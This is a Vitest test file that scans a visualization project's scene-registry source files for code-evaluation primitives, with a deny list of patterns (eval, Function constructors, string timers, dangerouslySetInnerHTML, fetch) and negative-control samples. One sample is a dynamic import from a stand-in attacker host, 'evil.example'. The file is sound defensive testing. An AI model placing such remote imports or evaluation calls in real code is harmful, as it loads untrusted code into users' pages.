import { describe, it, expect } from 'vitest'
import { readFileSync } from 'node:fs'
import { dirname, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'

// REG-01: the registry path never evaluates strings as code. This is a source scan over the files that turn a
// spec into DOM. jsdom replaces the global URL class, so paths are built from strings.
const here = dirname(fileURLToPath(import.meta.url))
const srcRoot = resolve(here, '..', '..')

const SCANNED = [
  'viz/core/sceneSpec.ts',
  'viz/plots/sceneRegistry.tsx',
  'viz/presets/nbaShotScene.ts',
  'components/nba/NbaShotChart.tsx',
]

/** Removes // and block comments while leaving string, template and character content (such as '://') intact. */
export function stripComments(src: string): string {
  let out = ''
  let i = 0
  while (i < src.length) {
    const c = src[i]
    const n = src[i + 1]
    if (c === '"' || c === "'" || c === '`') {
      let j = i + 1
      while (j < src.length && src[j] !== c) j += src[j] === '\\' ? 2 : 1
      out += src.slice(i, j + 1)
      i = j + 1
    } else if (c === '/' && n === '/') {
      while (i < src.length && src[i] !== '\n') i++
    } else if (c === '/' && n === '*') {
      const end = src.indexOf('*/', i + 2)
      i = end === -1 ? src.length : end + 2
    } else {
      out += c
      i++
    }
  }
  return out
}

const FORBIDDEN: ReadonlyArray<{ name: string; re: RegExp; sample: string }> = [
  { name: 'eval', re: /\beval\s*\(/, sample: 'eval("1")' },
  { name: 'new Function', re: /\bnew\s+Function\s*\(/, sample: 'new Function("return 1")' },
  { name: 'Function call', re: /(?<![.\w])Function\s*\(/, sample: 'Function("return 1")()' },
  { name: 'string setTimeout', re: /\bsetTimeout\s*\(\s*['"`]/, sample: 'setTimeout("go()", 1)' },
  { name: 'string setInterval', re: /\bsetInterval\s*\(\s*['"`]/, sample: "setInterval('go()', 1)" },
  { name: 'dangerouslySetInnerHTML', re: /dangerouslySetInnerHTML/, sample: '<div dangerouslySetInnerHTML={{ __html: x }} />' },
  { name: 'remote dynamic import', re: /\bimport\s*\(\s*['"`]\s*https?:/, sample: 'import("https://evil.example/x.js")' },
  { name: 'fetch', re: /(?<![.\w])fetch\s*\(/, sample: 'fetch("/api")' },
]

function violations(src: string): string[] {
  const code = stripComments(src)
  return FORBIDDEN.filter((f) => f.re.test(code)).map((f) => f.name)
}

describe('scene registry path has no evaluation primitives', () => {
  it('scans all four registry-path files', () => {
    expect(SCANNED).toHaveLength(4)
    for (const rel of SCANNED) {
      const src = readFileSync(resolve(srcRoot, rel), 'utf8')
      expect(src.length, rel).toBeGreaterThan(100)
      expect(violations(src), rel).toEqual([])
    }
  })

  describe('negative controls', () => {
    for (const f of FORBIDDEN) {
      it(`detects ${f.name}`, () => {
        expect(violations(`const a = 1\n${f.sample}\n`)).toContain(f.name)
      })
    }

    it('ignores forbidden tokens that only appear in comments', () => {
      expect(violations('// eval("x")\n/* fetch("/a") */\nconst ok = 1')).toEqual([])
    })

    it('does not corrupt strings containing ://', () => {
      const src = 'const u = "https://example.com/a"; eval("1")'
      expect(stripComments(src)).toContain('"https://example.com/a"')
      expect(violations(src)).toContain('eval')
    })
  })
})
